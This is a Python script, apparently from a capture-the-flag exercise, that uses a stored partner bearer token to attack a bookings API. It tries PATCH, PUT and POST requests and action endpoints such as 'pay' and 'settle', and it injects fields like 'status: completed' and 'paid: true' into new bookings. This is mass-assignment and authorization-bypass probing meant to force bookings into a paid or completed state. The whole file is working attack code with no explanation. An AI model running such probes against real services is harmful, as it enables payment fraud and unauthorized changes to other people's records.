import sys,json,urllib.request,urllib.error
sys.path.insert(0,"/tmp/argus_ctf_ferrymoor")
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
tok=open("/tmp/argus_ctf_ferrymoor/partner_token_fresh.txt").read().strip()
def call(method, path, body=None):
    h={"Authorization":"Bearer "+tok,"Accept":"application/json"}
    data=None
    if body is not None: data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=data,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=15) as resp: return resp.status, resp.read().decode()[:300]
    except urllib.error.HTTPError as e: return e.code, e.read().decode()[:300]
    except Exception as e: return "ERR", str(e)[:100]
BID="bkg_1819335d00ef1eac"
print("GET by id:", call("GET",f"/api/partner/v2/bookings/{BID}"))
for m in ["PATCH","PUT","POST"]:
    for b in [{"status":"completed"},{"status":"confirmed"},{"status":"paid"},{"completed":True}]:
        print(m,"id",b,"->",call(m,f"/api/partner/v2/bookings/{BID}",b))
for act in ["confirm","complete","pay","cancel","settle"]:
    print("POST action",act,"->",call("POST",f"/api/partner/v2/bookings/{BID}/{act}",{}))
print("--- create with extra fields ---")
for extra in [{"status":"completed"},{"status":"confirmed"},{"completed":True},{"state":"completed"},{"paid":True}]:
    body={"client_name":"MA-"+"_".join(extra.keys()),**extra}
    print(extra,"->",call("POST","/api/partner/v2/bookings",body))
